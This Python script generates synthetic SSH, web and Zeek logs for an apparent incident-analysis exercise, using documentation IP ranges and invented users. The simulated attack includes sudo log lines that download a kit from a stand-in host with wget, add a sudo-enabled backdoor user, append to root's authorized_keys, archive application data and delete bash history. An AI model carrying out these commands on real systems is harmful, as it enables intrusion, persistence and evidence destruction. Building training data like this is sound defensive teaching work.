"""Write the sample logs in samples/. Every host, user and address is made up.

Public addresses come from the documentation ranges in RFC 5737. The three logs
record time in three ways: local time without a year, local time with an offset,
and Unix time. Merging them correctly is part of the exercise.
"""

from __future__ import annotations

import json
from datetime import datetime, timedelta
from pathlib import Path
from zoneinfo import ZoneInfo

SAMPLES = Path(__file__).resolve().parent.parent / "samples"
BERLIN = ZoneInfo("Europe/Berlin")
START = datetime(2026, 11, 10, 2, 0, tzinfo=BERLIN)
ATTACKER, SERVER = "203.0.113.66", "10.0.5.20"
BROWSER = "Mozilla/5.0 (X11; Linux x86_64)"


def at(seconds: int) -> datetime:
    return START + timedelta(seconds=seconds)


def auth() -> list[str]:
    rows: list[tuple[int, str]] = []

    def ssh(second: int, user: str, ip: str, ok: bool, invalid: bool = False) -> None:
        verb = "Accepted publickey" if ok and user == "admin" else "Accepted password" if ok else "Failed password"
        who = f"invalid user {user}" if invalid else user
        rows.append((second, f"sshd[{2000 + second % 900}]: {verb} for {who} from {ip} port 50122 ssh2"))

    def sudo(second: int, user: str, command: str) -> None:
        rows.append((second, f"sudo:   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={command}"))

    # An administrator doing normal work with commands that also appear in attacks.
    ssh(300, "admin", "10.0.1.8", True)
    sudo(340, "admin", "/usr/bin/apt-get update")
    sudo(420, "admin", "/usr/bin/crontab -e")
    sudo(500, "admin", "/usr/bin/curl -fsS https://repo.example.org/key.asc -o /root/key.asc")
    # A user who mistypes twice.
    ssh(900, "lena", "10.0.1.31", False)
    ssh(908, "lena", "10.0.1.31", False)
    ssh(915, "lena", "10.0.1.31", True)

    # The attack: guessing, a login, then persistence and cleanup.
    for i, name in enumerate(["root", "test", "oracle", "backup"] * 2):
        ssh(3600 + i * 4, name, ATTACKER, False, invalid=name in {"test", "oracle"})
    for i in range(14):
        ssh(3640 + i * 5, "deploy", ATTACKER, False)
    ssh(3715, "deploy", ATTACKER, True)
    sudo(3800, "deploy", "/usr/bin/wget http://198.51.100.40/kit.tgz -O /tmp/kit.tgz")
    sudo(3900, "deploy", "/usr/sbin/useradd -m -s /bin/bash svc-sync")
    rows.append((3901, "useradd[3102]: new user: name=svc-sync, UID=1004, GID=1004, home=/home/svc-sync, shell=/bin/bash, from=/dev/pts/1"))
    sudo(3920, "deploy", "/usr/sbin/usermod -aG sudo svc-sync")
    rows.append((3921, "usermod[3110]: add 'svc-sync' to group 'sudo'"))
    sudo(3990, "deploy", "/usr/bin/tee -a /root/.ssh/authorized_keys")
    sudo(4060, "deploy", "/usr/bin/crontab /tmp/job")
    ssh(4300, "svc-sync", ATTACKER, True)
    sudo(5400, "svc-sync", "/usr/bin/tar czf /tmp/db.tgz /var/lib/app")
    sudo(6300, "svc-sync", "/usr/bin/rm -f /home/deploy/.bash_history")
    # The real owner logs in later. An analyst has to decide what this is.
    ssh(21600, "deploy", "10.0.1.44", True)

    return [f"{at(s):%b} {at(s).day:>2} {at(s):%H:%M:%S} web01 {text}" for s, text in sorted(rows)]


def web() -> list[str]:
    rows: list[tuple[int, str, str, str, int, str]] = []
    for i in range(40):
        path = ["/", "/pricing", "/assets/site.css", "/contact"][i % 4]
        rows.append((i * 190, f"192.0.2.{10 + i % 7}", "GET", path, 200, BROWSER))
    rows.append((1200, "192.0.2.12", "GET", "/favicon.ico", 404, BROWSER))
    for i in range(25):
        path = f"/{['admin', 'backup', 'old', '.git', 'wp-login.php'][i % 5]}{i}"
        rows.append((2400 + i * 2, ATTACKER, "GET", path, 404, BROWSER))
    rows.append((2700, ATTACKER, "POST", "/profile/avatar", 302, BROWSER))
    for i in range(3):
        rows.append((2730 + i * 20, ATTACKER, "POST", "/uploads/avatar.php", 200, BROWSER))
    return [
        f'{ip} - - [{at(s):%d/%b/%Y:%H:%M:%S %z}] "{method} {path} HTTP/1.1" {status} 512 "-" "{agent}"'
        for s, ip, method, path, status, agent in sorted(rows)
    ]


def zeek() -> list[str]:
    rows = [
        (600, SERVER, "10.0.5.30", 5432, 180_000_000),  # internal database sync
        (700, SERVER, "192.0.2.200", 443, 48_000),
        (3800, SERVER, "198.51.100.40", 80, 900),
        (5500, SERVER, "198.51.100.40", 443, 190_000_000),
        (5900, SERVER, "198.51.100.40", 443, 85_000_000),
    ]
    return [
        json.dumps(
            {
                "ts": at(s).timestamp(),
                "id.orig_h": origin,
                "id.orig_p": 40000 + s % 1000,
                "id.resp_h": target,
                "id.resp_p": port,
                "proto": "tcp",
                "orig_bytes": sent,
                "resp_bytes": 4096,
            }
        )
        for s, origin, target, port, sent in rows
    ]


if __name__ == "__main__":
    SAMPLES.mkdir(exist_ok=True)
    for name, lines in {"auth.log": auth(), "access.log": web(), "conn.log": zeek()}.items():
        (SAMPLES / name).write_text("\n".join(lines) + "\n", encoding="utf-8", newline="\n")
        print(f"{name}: {len(lines)} lines")
